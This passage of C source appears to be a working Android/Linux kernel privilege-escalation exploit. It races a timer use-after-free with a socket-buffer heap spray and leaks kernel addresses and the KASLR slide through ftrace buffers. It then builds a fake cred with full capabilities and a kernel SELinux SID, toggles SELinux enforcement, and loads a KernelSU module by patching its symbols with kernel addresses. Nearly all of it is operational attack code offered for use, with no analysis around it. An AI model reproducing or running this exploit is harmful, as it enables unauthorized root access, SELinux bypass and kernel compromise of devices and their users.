    int fd = open("/sys/fs/selinux/enforce", O_WRONLY);
    int rc = -1;

    if (fd >= 0) {
        rc = write(fd, "1", 1) == 1 ? 0 : -1;
        close(fd);
    }
    logf("[child] restore SELinux enforcing rc=%d errno=%d\n", rc, errno);
    return rc;
}

struct plant_res
{
    unsigned long long A;
    int ok;
    int retry;
};

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw);

static int stage_write(unsigned long long target, int mode,
                       const char *what, unsigned char *raw,
                       struct plant_res *out)
{
    struct plant_res r;

    for (int attempt = 1; attempt <= 3; attempt++)
    {
        memset(&r, 0, sizeof(r));
        logf("[+] stage %s target=%#llx mode=%s attempt=%d\n", what, target,
             mode == 3 ? "parent_ptr" : mode == 2 ? "fake" : "zero",
             attempt);
        run_plant(target, 1, mode, &r, raw);
        if (r.ok)
        {
            if (out)
                *out = r;
            return 0;
        }
        if (!r.retry)
        {
            logf("[-] stage %s failed\n", what);
            return -1;
        }
    }
    logf("[-] stage %s exhausted retries\n", what);
    return -1;
}

#define SPRAY_THREADS 8
#define SPRAY_SOCKS 2048
#define SPRAY_PRE 2000
#define SPRAY_POST 10000
static _Atomic int g_burst, g_burst2, g_stop_spray;
static int g_pool[SPRAY_SOCKS][2];
static int g_pool_n;
static int g_rawfd[8] = {-1, -1, -1, -1, -1, -1, -1, -1};
static _Atomic int g_spray_tids[SPRAY_THREADS];

struct spray_arg
{
    unsigned char *payload;
    int sock_first, sock_count, cpu, idx;
};

static int ensure_pool(void)
{
    int snd = 16 << 20;

    if (!g_pool_n)
    {
        for (int i = 0; i < SPRAY_SOCKS; i++)
        {
            if (socketpair(AF_UNIX, SOCK_STREAM, 0, g_pool[i]))
                break;
            setsockopt(g_pool[i][0], SOL_SOCKET, SO_SNDBUF, &snd, sizeof(snd));
            setsockopt(g_pool[i][1], SOL_SOCKET, SO_RCVBUF, &snd, sizeof(snd));
            g_pool_n++;
        }
    }
    if (g_pool_n < SPRAY_THREADS * 32)
    {
        logf("[-] only %d spray sockets (need %d)\n", g_pool_n,
             SPRAY_THREADS * 32);
        return -1;
    }
    logf("[+] spray pool=%d sockets, %d per thread\n", g_pool_n,
         g_pool_n / SPRAY_THREADS);
    return 0;
}

static void ensure_raw(void)
{
    for (int cpu = 0; cpu < 8; cpu++)
    {
        char path[128];

        if (g_rawfd[cpu] >= 0)
            continue;
        snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe_raw", cpu);
        g_rawfd[cpu] = open(path, O_RDONLY | O_NONBLOCK);
    }
}

static long read_fd(int fd, unsigned char *buf, size_t cap)
{
    size_t tot = 0;

    if (fd < 0)
        return 0;
    while (tot < cap)
    {
        ssize_t r = read(fd, buf + tot, cap - tot);

        if (r <= 0)
            break;
        tot += (size_t)r;
    }
    return (long)tot;
}

/*
 * A page_alloc for the victim pfn is only a hit if one of our spray threads
 * performed it.  A system allocation can take the freed page first; reaping
 * that node would treat the system page contents as an rb_node and panic.
 */
static int scan_page_alloc_ours(const unsigned char *b, size_t n,
                                unsigned long long pfn)
{
    for (size_t i = 16; i + 12 <= n; i += 4)
    {
        int pid;

        if (u64(b, i) != pfn || (int)u32(b, i + 8) != 1)
            continue;
        if ((u32(b, i - 8) & 0xffff) != g_t_page_alloc)
            continue;
        pid = (int)u32(b, i - 4);
        for (int j = 0; j < SPRAY_THREADS; j++)
            if (pid == atomic_load(&g_spray_tids[j]))
                return 1;
    }
    return 0;
}

static void *spray_thread(void *x)
{
    struct spray_arg *a = x;
    int w = 0;

    atomic_store(&g_spray_tids[a->idx], (int)syscall(SYS_gettid));
    pin(a->cpu);
    while (!atomic_load(&g_burst))
    {
        /* Failure paths join these threads without releasing them. */
        if (atomic_load(&g_stop_spray))
            return NULL;
        sched_yield();
    }
    /* Phase 1 runs before the target execs; it catches an early free. */
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    /* Phase 2 is released when the parent sees the victim page free. */
    while (!atomic_load(&g_burst2) && !atomic_load(&g_stop_spray))
        sched_yield();
    while (!atomic_load(&g_stop_spray) && w < SPRAY_PRE + SPRAY_POST)
    {
        int k = a->sock_first + (w % a->sock_count);

        (void)write(g_pool[k][0], a->payload, SOCKBUF);
        w++;
    }
    return NULL;
}

static void spray_join(pthread_t *th, const int *created)
{
    for (int i = 0; i < SPRAY_THREADS; i++)
        if (created[i])
            (void)pthread_join(th[i], NULL);
}

static void close_pipe(int p[2])
{
    for (int i = 0; i < 2; i++)
        if (p[i] >= 0)
        {
            close(p[i]);
            p[i] = -1;
        }
}

static void close_timer_go(void)
{
    if (g_timer_go_w >= 0)
    {
        close(g_timer_go_w);
        g_timer_go_w = -1;
    }
}

static void run_plant(unsigned long long target, int tag, int mode,
                      struct plant_res *res, unsigned char *raw)
{
    unsigned long long ptrs[NTIMERS];
    unsigned long long pfn = 0, slab_pfn = 0;
    unsigned char *payload = NULL;
    pthread_t th[SPRAY_THREADS];
    struct spray_arg args[SPRAY_THREADS];
    int created[SPRAY_THREADS] = {0};
    int ready_p[2] = {-1, -1}, ack_p[2] = {-1, -1};
    int tid_p[2] = {-1, -1}, timer_go[2] = {-1, -1};
    memset(res, 0, sizeof(*res));
    if (pipe(ready_p) || pipe(ack_p) || pipe(tid_p) || pipe(timer_go))
    {
        logf("[-] plant%d pipe failed\n", tag);
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    pid_t T = fork();
    if (T < 0)
    {
        logf("[-] plant%d fork failed\n", tag);
        close_pipe(ready_p);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_pipe(timer_go);
        return;
    }
    if (T == 0)
    {
        close(ready_p[0]);
        close(ack_p[1]);
        close(tid_p[0]);
        close(timer_go[1]);
        g_ready_w = ready_p[1];
        g_ack_r = ack_p[0];
        g_tid_w = tid_p[1];
        g_timer_go_r = timer_go[0];
        run_target();
        _exit(115);
    }
    close(ready_p[1]);
    ready_p[1] = -1;
    close(ack_p[0]);
    ack_p[0] = -1;
    close(tid_p[1]);
    tid_p[1] = -1;
    close(timer_go[0]);
    timer_go[0] = -1;
    g_timer_go_w = timer_go[1];
    timer_go[1] = -1;
    char ch;
    int ready = read(ready_p[0], &ch, 1) == 1;
    close(ready_p[0]);
    ready_p[0] = -1;
    if (!ready)
    {
        logf("[-] plant%d trigger never ready\n", tag);
        close_pipe(ack_p);
        close_pipe(tid_p);
        close_timer_go();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        res->retry = 1;
        return;
    }
    trace_start();
    if (write(ack_p[1], "A", 1) != 1)
        logf("[-] ack failed\n");
    close(ack_p[1]);
    ack_p[1] = -1;
    int etid = 0;
    int got_tid = read(tid_p[0], &etid, sizeof(etid)) == sizeof(etid);
    close(tid_p[0]);
    tid_p[0] = -1;
    if (!got_tid)
        logf("[-] exec tid not received\n");

    /*
     * The exec thread is paused after creating its 4096 timers.  Capture V,
     * the slab pfn and the linear-map base now, before the exec/free, so the
     * spray is already running when the victim slab returns to the buddy.
     */
    long n = read_cpu(g_cpu, raw, 48u << 20);
    unsigned long long kept[NTIMERS];
    unsigned long long V = 0, site0 = 0;
    unsigned long long vslab;
    int nrec, nkeep = 0, slab_own = 0, free_seen = 0;

    nrec = n > 0 ? scan_timer_allocs(raw, (size_t)n, etid, ptrs, NTIMERS,
                                     &site0)
                 : 0;
    if (!nrec || !site0)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim not captured (recs=%d)\n", tag, nrec);
        close_timer_go();
        res->retry = 1;
        return;
    }
    {
        int ns = 0, np = 0;
        unsigned long long base;

        base = plant_base(raw, (size_t)n, etid, ptrs, nrec, &ns, &np);
        if (is_m08_build() && base && base != g_base) {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d M08 base mismatch=%#llx expected=%#llx\n",
                 tag, base, g_base);
            close_timer_go();
            res->retry = 1;
            return;
        }
        if (!base)
            base = g_base;
        if (!base || base < 0xffffff0000000000ULL ||
            base > 0xffffffc000000000ULL)
        {
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            logf("[-] plant%d bad base=%#llx ns=%d np=%d recs=%d\n",
                 tag, base, ns, np, nrec);
            close_timer_go();
            res->retry = 1;
            return;
        }
        g_base = base;
        /*
         * The linear map is [base, 0xffffffc000000000) on this VA layout;
         * physical RAM is sparse and extends well past 16 GiB, so do not
         * bound by RAM size.  A pointer outside this window is a stale
         * kmem record or a mis-scanned site collision and must not shift
         * the victim index.
         */
        for (int i = 0; i < nrec; i++)
            if (ptrs[i] >= base && ptrs[i] < 0xffffffc000000000ULL)
                kept[nkeep++] = ptrs[i];
        logf("[+] plant%d base=%#llx slabs=%d pfns=%d recs=%d kept=%d\n",
             tag, base, ns, np, nrec, nkeep);
    }
    if (nkeep <= VICTIM_IDX)
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim index missing (kept=%d)\n", tag, nkeep);
        close_timer_go();
        res->retry = 1;
        return;
    }
    V = kept[VICTIM_IDX];
    vslab = V & ~0x1fffULL;
    for (int i = 0; i < nkeep; i++)
        if ((kept[i] & ~0x1fffULL) == vslab)
            slab_own++;
    /*
     * The victim slab must be ours end to end: a single foreign k_itimer in
     * the same 8 KiB page keeps it off the buddy list forever, so the burst
     * can never see it (free_seen=0).  Draw again instead of racing a page
     * that cannot free.
     */
    if (slab_own < (int)(0x2000 / TIMER_ALLOC))
    {
        trace_stop();
        kill(T, SIGKILL);
        waitpid(T, NULL, 0);
        logf("[-] plant%d victim slab shared (%d/%d own); retryable\n",
             tag, slab_own, (int)(0x2000 / TIMER_ALLOC));
        close_timer_go();
        res->retry = 1;
        return;
    }
    pfn = (V - g_base) >> 12;
    slab_pfn = pfn & ~1ULL;
    /* M08's trace record stores the full 64-bit call_site.  Its KASLR slide
     * can exceed 4 GiB; using only the low 32 bits misaddresses .data/.bss
     * and every symbol passed to the KernelSU loader.  Other profiles keep
     * their original low-32-bit handling until verified individually. */
    {
        unsigned long long slide = site0 - STATIC_TIMER_SITE;

        if (!is_m08_build())
            slide &= 0xffffffffULL;

        if (!(slide & 0x1fffffULL) &&
            (!is_m08_build() ||
             (site0 >= STATIC_TIMER_SITE &&
              slide == g_calibrated_slide)))
            g_slide = slide;
        else if (is_m08_build() || mode == 2)
        {
            /* The exec never ran, so the target can be reaped safely. */
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            close_timer_go();
            logf("[-] plant%d unusable slide=%#llx site0=%#llx; retryable\n",
                 tag, slide, site0);
            res->retry = 1;
            return;
        }
        else
            logf("[!] plant%d unusable slide=%#llx site0=%#llx (unused)\n",
                 tag, slide, site0);
    }

    if (g_retarget_pow && mode == 0 && g_base) {
        if (!g_phys_kernel_base)
            discover_phys_kernel_base(raw);
        if (g_phys_kernel_base) {
            unsigned long long new_t = kimg_to_lm(PANIC_ON_WARN_STATIC);
            logf("[+] plant%d retarget pow: %#llx -> %#llx (base=%#llx)\n",
                 tag, target, new_t, g_base);
            target = new_t;
        }
    }

    {
        size_t off = (size_t)((V & 0x1fff) + 0x78);

        payload = malloc(SOCKBUF);
        if (!payload)
        {
            close_timer_go();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            return;
        }
        if (mode == 2)
        {
            unsigned long long page = V & ~0x1fffULL;
            unsigned long long *c = (unsigned long long *)(payload + off);
            size_t blob = 0, cand[] = {0x1f00, 0x1000, 0x1800, 0x800, 0x100, 0x0};
            int fit = 0;

            if (off + CRED_REQ > 0x2000)
            {
                logf("[-] plant%d fake cred spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            for (size_t i = 0; i < sizeof(cand) / sizeof(cand[0]); i++) {
                size_t b = cand[i];
                if (b + 0x40 > 0x2000)
                    continue;
                if (b + 0x40 <= off || off + CRED_REQ <= b) {
                    blob = b;
                    fit = 1;
                    break;
                }
            }
            if (!fit)
            {
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            build_payload(payload, off, V + 0x78, target);
            c[3] = 0x7fffffffffffffffULL; /* timerqueue expires; also egid/fsuid */
            c[4] = 0; /* fsgid/securebits */
            if (CRED_UID_OFF == 8)
            {
                c[5] = 0; /* securebits */
                for (int i = 6; i <= 10; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            else
            {
                for (int i = 5; i <= 9; i++)
                    c[i] = FULLCAP; /* inh/prm/eff/bset/ambient */
            }
            {
                size_t sec = CRED_UID_OFF == 8 ? 0x80 : 0x78;

                *(unsigned long long *)(payload + off + sec) =
                    page + blob; /* security */
                *(unsigned long long *)(payload + off + sec + 8) =
                    ROOT_USER_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 16) =
                    INIT_USER_NS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 24) =
                    INIT_UCOUNTS_STATIC + g_slide;
                *(unsigned long long *)(payload + off + sec + 32) =
                    INIT_GROUPS_STATIC + g_slide;
            }
            /* SELinux's cred blob offset comes from the profile: 0 when it
             * is the only cred blob, 8 when landlock precedes it. */
            *(unsigned int *)(payload + blob + SELINUX_CRED_OFF) =
                SELINUX_SID_KERNEL;
            *(unsigned int *)(payload + blob + SELINUX_CRED_OFF + 4) =
                SELINUX_SID_KERNEL;
            logf("[+] plant%d fake cred off=%#zx blob=%#zx sec=%#llx\n",
                 tag, off, blob, page + blob);
        }
        else if (mode == 3)
        {
            unsigned long long node = V + 0x78;
            unsigned long long parent = node + 0x40;

            if (off + 0x58 > SOCKBUF) {
                logf("[-] plant%d parent node spills off=%#zx; retryable\n",
                     tag, off);
                kill(T, SIGKILL);
                waitpid(T, NULL, 0);
                free(payload);
                payload = NULL;
                close_timer_go();
                res->retry = 1;
                return;
            }
            build_payload(payload, off, parent, target);
            *(unsigned long long *)(payload + off + 0x18) =
                0x7fffffffffffffffULL;
            /* rb_next(victim): parent->rb_right == victim, then parent
             * has no parent.  The leftmost cache becomes NULL. */
            *(unsigned long long *)(payload + off + 0x48) = node;
            logf("[+] plant%d separate parent=%#llx node=%#llx\n",
                 tag, parent, node);
        }
        else
        {
            build_payload(payload, off, 0, target);
        }
        slab_usage("pre-exec");
        logf("[+] plant%d V=%#llx A=%#llx pfn=%#llx slab=%#llx slide=%#llx "
             "recs=%d slab_own=%d/%d base=%#llx\n",
             tag, V, V + 0x78, pfn, slab_pfn, g_slide, nrec, slab_own,
             (int)(0x2000 / TIMER_ALLOC), g_base);
    }

    atomic_store(&g_burst, 0);
    atomic_store(&g_burst2, 0);
    atomic_store(&g_stop_spray, 0);
    {
        int per = g_pool_n / SPRAY_THREADS;

        for (int i = 0; i < SPRAY_THREADS; i++)
        {
            args[i].payload = payload;
            args[i].sock_first = i * per;
            args[i].sock_count = per;
            args[i].cpu = i;
            args[i].idx = i;
            atomic_store(&g_spray_tids[i], -1);
            if (pthread_create(&th[i], NULL, spray_thread, &args[i]) == 0)
                created[i] = 1;
        }
    }
    /*
     * Release the race without spray CPU contention; V is already captured,
     * so the burst can start immediately after the zombie appears.
     */
    logf("[+] plant%d spray armed, releasing target\n", tag);
    long go_ms = now_ms();
    if (g_timer_go_w >= 0)
    {
        ssize_t wn;
        int werr = 0;

        do
            wn = write(g_timer_go_w, "x", 1);
        while (wn < 0 && errno == EINTR);
        if (wn != 1)
            werr = errno;
        close_timer_go();
        if (wn != 1)
        {
            /* No go byte reached the target, so its exec never started and
             * no stale node exists.  Reap it and retry. */
            logf("[-] plant%d timer go failed errno=%d; retryable\n", tag, werr);
            atomic_store(&g_stop_spray, 1);
            atomic_store(&g_burst2, 1);
            spray_join(th, created);
            trace_stop();
            kill(T, SIGKILL);
            waitpid(T, NULL, 0);
            free(payload);
            payload = NULL;
            res->retry = 1;
            return;
        }
    }

    siginfo_t si;
    if (wait_zombie(T, &si))
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        logf("[-] plant%d no zombie after %ldms; holding child\n", tag,
             now_ms() - go_ms);
        g_held++;
        return;
    }
    logf("[+] plant%d target=%d etid=%d zombie code=%d status=%d after %ldms\n",
         tag, T, etid, si.si_code, si.si_status, now_ms() - go_ms);
    if (si.si_code != CLD_KILLED)
    {
        atomic_store(&g_stop_spray, 1);
        atomic_store(&g_burst2, 1);
        spray_join(th, created);
        trace_stop();
        if (si.si_code == CLD_EXITED)
        {
            int st = 0;

            /* execve succeeded: no stale node, safe to reap and retry. */
            waitpid(T, &st, 0);
            logf("[-] plant%d exec succeeded (status=%d); retryable\n",
                 tag, si.si_status);
            res->retry = 1;
            free(payload);
            return;
        }
        logf("[-] plant%d reap status not SIGKILL; holding zombie\n", tag);
        g_held++;
        return;
    }
    atomic_store(&g_burst, 1);
    /*
     * Phase 1 is already spraying.  When the victim page is freed, release
     * phase 2 immediately; detecting the free before the allocation would
     * otherwise leave the page to the next caller.
     */
    long t1 = now_ms();
    int hit = 0;

    while (!hit && now_ms() - t1 < 15000)
    {
        for (int cpu = 0; cpu < 8 && !hit; cpu++)
        {
            long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

            if (m <= 0)
                continue;
            if (scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            {
                hit = 1;
            }
            else if (!free_seen &&
                     scan_page_free(raw, (size_t)m, slab_pfn))
            {
                free_seen = 1;
                atomic_store(&g_burst2, 1);
            }
        }
        if (!hit)
            usleep(50);
    }
    atomic_store(&g_stop_spray, 1);
    atomic_store(&g_burst2, 1);
    spray_join(th, created);
    trace_stop();
    for (int cpu = 0; cpu < 8 && !hit; cpu++)
    {
        long m = read_fd(g_rawfd[cpu], raw, 32u << 20);

        if (m > 0 && scan_page_alloc_ours(raw, (size_t)m, slab_pfn))
            hit = 1;
    }
    logf("[+] plant%d free_seen=%d burst hit=%d after %ldms\n",
         tag, free_seen, hit, now_ms() - t1);
    if (!hit)
    {
        logf("[-] plant%d burst missed; holding zombie, retryable\n", tag);
        g_held++;
        res->retry = 1;
        free(payload);
        return;
    }

    usleep(1000);
    int st = 0;
    waitpid(T, &st, 0);
    logf("[+] plant%d reaped status=%#x\n", tag, st);
    res->A = V + 0x78 + (mode == 3 ? 0x40 : 0);
    res->ok = 1;
    logf("[+] plant%d write mode=%s target=%#llx\n", tag,
         mode == 3 ? "parent_ptr" : mode == 2 ? "fake" : "zero", target);
    free(payload);
}

/*
 * The child execs this binary so that it owns a private real cred.  The exec
 * allocation is captured from the kmem trace; the child then blocks on fd 3
 * and reports readiness on fd 4.  On success it returns the cred address and
 * hands the pipe fds to the caller.
 */
static unsigned long long leak_cred(unsigned char *raw,
                                    pid_t *out_pid, int *out_go, int *out_st,
                                    int shell_mode,
                                    unsigned long long *task_out)
{
    for (int attempt = 0; attempt < 4; attempt++)
    {
        int go[2], st[2];
        pid_t p;
        long n;
        int c = 0, hello = 0, tc = 0;
        unsigned long long R = 0, site = 0, task = 0;

        if (pipe(go) || pipe(st))
            return 0;
        /*
         * Start tracing before fork so copy_process()'s task_struct
         * allocation is in the buffer.  The exec cred allocation follows.
         */
        trace_start();
        p = fork();
        if (p == 0)
        {
            int g2, s2;
            char ch;

            close(go[1]);
            close(st[0]);
            g2 = fcntl(go[0], F_DUPFD, 20);
            s2 = fcntl(st[1], F_DUPFD, 20);
            if (g2 < 0 || s2 < 0)
                _exit(125);
            close(go[0]);
            close(st[1]);
            dup2(g2, 3);
            close(g2);
            dup2(s2, 4);
            close(s2);
            if (g_ddimg || g_fake_stage || g_capload) {
                const char *log_path = g_ddimg ? "/data/local/tmp/.ddimg_log" :
                                                 "/data/local/tmp/.ksu_attempt_log";
                int logfd = open(log_path,
                                 O_WRONLY | O_CREAT | O_TRUNC, 0666);
                if (logfd >= 0) {
                    static const char marker[] = "[timer] pre-exec log opened\n";
                    write(logfd, marker, sizeof(marker) - 1);
                    fsync(logfd);
                    dup2(logfd, 5);
                    if (logfd != 5)
                        close(logfd);
                }
            }
            pin(g_cpu);
            if (read(3, &ch, 1) != 1)
                _exit(126);
            {
                const char *cmode = g_exitonly == 1 ? "exitonly" :
                                   g_exitonly == 2 ? "setuid" :
                                   g_exitonly == 3 ? "getuid" :
                                   g_exitonly == 4 ? "load" :
                                   g_exitonly == 5 ? "iotest" :
                                   g_noselinux ? "exitonly" :
                                   g_extract_diag ? "extract_diag" :
                                   shell_mode == 2 ? "probe" :
                                   shell_mode == 1 ? "shell" :
                                   g_ddimg ? "ddimg" :
                                   g_fake_stage ? "fake" : "verify";
                char *const av[] = {(char *)"/proc/self/exe", (char *)"wait",
                                    (char *)cmode, NULL};
                static char cmd_env[4096];
                static char ext_env[4096];
                static char manager_env[64];
                char *ce = getenv("TIMER_CMD");
                char *ex = getenv("TIMER_EXTRACT");
                char *cap = g_capload ? (char *)"TIMER_CAPLOAD=1" : NULL;
                int ne = 0;
                char *ep_buf[8];
                ep_buf[ne++] = (char *)"PATH=/system/bin:/system/xbin";
                if (ce && ce[0]) {
                    snprintf(cmd_env, sizeof(cmd_env), "TIMER_CMD=%s", ce);
                    ep_buf[ne++] = cmd_env;
                }
                if (ex && ex[0]) {
                    snprintf(ext_env, sizeof(ext_env), "TIMER_EXTRACT=%s", ex);
                    ep_buf[ne++] = ext_env;
                }
                if (cap)
                    ep_buf[ne++] = cap;
                if (g_capload_manager_appid) {
                    snprintf(manager_env, sizeof(manager_env),
                             "TIMER_MANAGER_APPID=%u", g_capload_manager_appid);
                    ep_buf[ne++] = manager_env;
                }
                ep_buf[ne] = NULL;
                execve("/proc/self/exe", av, ep_buf);
            }
            _exit(127);
        }
        if (p < 0)
        {
            close(go[0]);
            close(go[1]);
            close(st[0]);
            close(st[1]);
            return 0;
        }
        close(go[0]);
        close(st[1]);
        if (write(go[1], "A", 1) != 1)
            logf("[!] leak go write failed\n");
        usleep(50000);
        trace_stop();
        n = read_cpu(g_cpu, raw, 48u << 20);
        if (n > 0)
        {
            c = scan_cred_allocs(raw, (size_t)n, (int)p, &site, &R);
            tc = scan_task_allocs(raw, (size_t)n, getpid(), &task);
        }
        if (R && (!g_fake_stage || task))
        {
            struct pollfd pf = {.fd = st[0], .events = POLLIN};

            if (poll(&pf, 1, 2000) > 0 &&
                read(st[0], &hello, sizeof(hello)) == sizeof(hello) &&
                hello == CHILD_HELLO)
            {
                logf("[cred] attempt=%d child=%d R=%#llx site_low=%#llx "
                     "recs=%d task=%#llx task_recs=%d\n",
                     attempt, p, R, site & 0x1fffff, c, task, tc);
                *out_pid = p;
                *out_go = go[1];
                *out_st = st[0];
                *task_out = task;
                return R;
            }
        }
        logf("[cred] attempt=%d child=%d R=%#llx hello=%#x recs=%d "
             "task=%#llx task_recs=%d failed\n",
             attempt, p, R, hello, c, task, tc);
        close(go[1]);
        close(st[0]);
        kill(p, SIGKILL);
        waitpid(p, NULL, 0);
    }
    return 0;
}

/* --------------- in-process KernelSU module loader --------------- */

#define KO_PATH "/data/local/tmp/kernelsu.ko"
#define MAX_UNDEF 512

struct undef_sym {
    int idx;
    const char *name;
    unsigned long long addr;
};

static void *read_file(const char *path, size_t *out_len)
{
    int fd = open(path, O_RDONLY);
    if (fd < 0) return NULL;
    struct stat st;
    if (fstat(fd, &st) || st.st_size <= 0) { close(fd); return NULL; }
    void *buf = malloc((size_t)st.st_size);
    if (!buf) { close(fd); return NULL; }
    size_t done = 0;
    while (done < (size_t)st.st_size) {
        ssize_t r = read(fd, (char *)buf + done, (size_t)st.st_size - done);
        if (r <= 0) { free(buf); close(fd); return NULL; }
        done += (size_t)r;
    }
    close(fd);
    *out_len = (size_t)st.st_size;
    return buf;
}

static int parse_ko_undefs(void *ko, size_t ko_len,
                           struct undef_sym *out, int max_out)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)ko;
    if (ko_len < sizeof(*eh) || eh->e_shentsize < sizeof(Elf64_Shdr))
        return -1;
    Elf64_Shdr *shdrs = (Elf64_Shdr *)((char *)ko + eh->e_shoff);
    Elf64_Shdr *symtab_sh = NULL;
    for (int i = 0; i < eh->e_shnum; i++) {
        if (shdrs[i].sh_type == SHT_SYMTAB) { symtab_sh = &shdrs[i]; break; }
    }
    if (!symtab_sh) return -1;
    Elf64_Shdr *strtab_sh = &shdrs[symtab_sh->sh_link];
    char *strtab = (char *)ko + strtab_sh->sh_offset;
    Elf64_Sym *syms = (Elf64_Sym *)((char *)ko + symtab_sh->sh_offset);
    int nsym = (int)(symtab_sh->sh_size / sizeof(Elf64_Sym));
    int count = 0;
    for (int i = 1; i < nsym && count < max_out; i++) {
        if (syms[i].st_shndx == SHN_UNDEF && syms[i].st_name != 0) {
            out[count].idx = i;
            out[count].name = strtab + syms[i].st_name;
            out[count].addr = 0;
            count++;
        }
    }
    return count;
}

static int resolve_from_preresolved(struct undef_sym *undefs, int n_undef)
{
    int resolved = 0;
    for (int i = 0; i < n_undef; i++) {
        if (undefs[i].addr)
            continue;
        for (int j = 0; j < KSU_PRERESOLVED_COUNT; j++) {
            if (!strcmp(undefs[i].name, ksu_preresolved[j].name)) {
                undefs[i].addr = ksu_preresolved[j].static_addr + g_slide;
                resolved++;
                break;
            }
        }
    }
    return resolved;
}

static int patch_ko_symbols(void *ko, struct undef_sym *undefs, int n_undef)
{
    Elf64_Ehdr *eh = (Elf64_Ehdr *)ko;
    Elf64_Shdr *shdrs = (Elf64_Shdr *)((char *)ko + eh->e_shoff);
    Elf64_Shdr *symtab_sh = NULL;
    for (int i = 0; i < eh->e_shnum; i++) {
        if (shdrs[i].sh_type == SHT_SYMTAB) { symtab_sh = &shdrs[i]; break; }
    }
    if (!symtab_sh) return -1;
    Elf64_Sym *syms = (Elf64_Sym *)((char *)ko + symtab_sh->sh_offset);
    int patched = 0;
    for (int i = 0; i < n_undef; i++) {
        if (undefs[i].addr) {
            syms[undefs[i].idx].st_value = undefs[i].addr;
            syms[undefs[i].idx].st_shndx = SHN_ABS;
            patched++;
        }
    }
    return patched;
}

/* A fully prepatched M08 module contains boot-specific absolute addresses.
 * Reject it after a reboot, before finit_module can execute stale pointers. */
static int validate_m08_prepatched_ko(const void *ko, size_t ko_len,
                                      int allow_guard)
{
    const Elf64_Ehdr *eh = ko;
    if (ko_len < sizeof(*eh) || eh->e_shentsize != sizeof(Elf64_Shdr) ||
        eh->e_shoff > ko_len ||
        (size_t)eh->e_shnum > (ko_len - eh->e_shoff) / sizeof(Elf64_Shdr))
        return -1;
    const Elf64_Shdr *shdrs = (const void *)((const char *)ko + eh->e_shoff);
    const Elf64_Shdr *symtab = NULL;
    for (int i = 0; i < eh->e_shnum; i++) {
        if (shdrs[i].sh_type == SHT_SYMTAB) {
            symtab = &shdrs[i];
            break;
        }
    }
    if (!symtab || symtab->sh_link >= eh->e_shnum ||
        symtab->sh_offset > ko_len ||
        symtab->sh_size > ko_len - symtab->sh_offset ||
        symtab->sh_size % sizeof(Elf64_Sym))
        return -1;
    const Elf64_Shdr *strtab = &shdrs[symtab->sh_link];
    if (strtab->sh_offset > ko_len ||
        strtab->sh_size > ko_len - strtab->sh_offset)
        return -1;
    const Elf64_Sym *syms = (const void *)((const char *)ko + symtab->sh_offset);
    const char *strings = (const char *)ko + strtab->sh_offset;
    int matched = 0, init_cred_matched = 0;
    for (size_t i = 1; i < symtab->sh_size / sizeof(*syms); i++) {
        if (syms[i].st_shndx == SHN_UNDEF && syms[i].st_name != 0)
            return -1;
        if (syms[i].st_shndx != SHN_ABS ||
            syms[i].st_name >= strtab->sh_size)
            continue;
        const char *name = strings + syms[i].st_name;
        if (!memchr(name, 0, strtab->sh_size - syms[i].st_name))
            return -1;
        if (!strcmp(name, "init_cred")) {
            if (syms[i].st_value != 0xffffffc00a031aa8ULL + g_slide)
                return -1;
            init_cred_matched++;
        }
        for (int j = 0; j < KSU_PRERESOLVED_COUNT; j++) {
            if (!strcmp(name, ksu_preresolved[j].name)) {
                if (syms[i].st_value !=
                    ksu_preresolved[j].static_addr + g_slide)
                    return -1;
                matched++;
                break;
            }
        }
    }
    if (init_cred_matched == 1 &&
        (matched == 243 || matched == 228 || matched == 246 || matched == 249))
        return 0;
    return allow_guard && init_cred_matched == 0 &&
           (matched == 97 || matched == 123) ? 0 : -1;
}

static int load_kernelsu(void)
{
    int ret;

    logf("[load] reading %s...\n", KO_PATH);
    size_t ko_len = 0;
    void *ko = read_file(KO_PATH, &ko_len);
    if (!ko) { logf("[load] failed to read .ko: %d\n", errno); return -1; }
    logf("[load] .ko loaded: %zu bytes\n", ko_len);

    struct undef_sym *undefs = calloc(MAX_UNDEF, sizeof(*undefs));
    if (!undefs) { free(ko); return -1; }

    int n_undef = parse_ko_undefs(ko, ko_len, undefs, MAX_UNDEF);
    if (n_undef < 0) {
        logf("[load] ELF parse failed\n");
        free(undefs); free(ko); return -1;
    }
    logf("[load] %d undefined symbols to resolve\n", n_undef);
    if (getenv("TIMER_CAPLOAD") && n_undef == 0) {
        if (validate_m08_prepatched_ko(ko, ko_len, 0)) {
            logf("[load] prepatched module addresses do not match this boot; aborting\n");
            free(undefs); free(ko); errno = EINVAL; return -1;
        }
        logf("[load] prepatched symbols match this boot's slide\n");
    }

    logf("[load] resolving from pre-resolved symbol table...\n");
    int resolved = resolve_from_preresolved(undefs, n_undef);
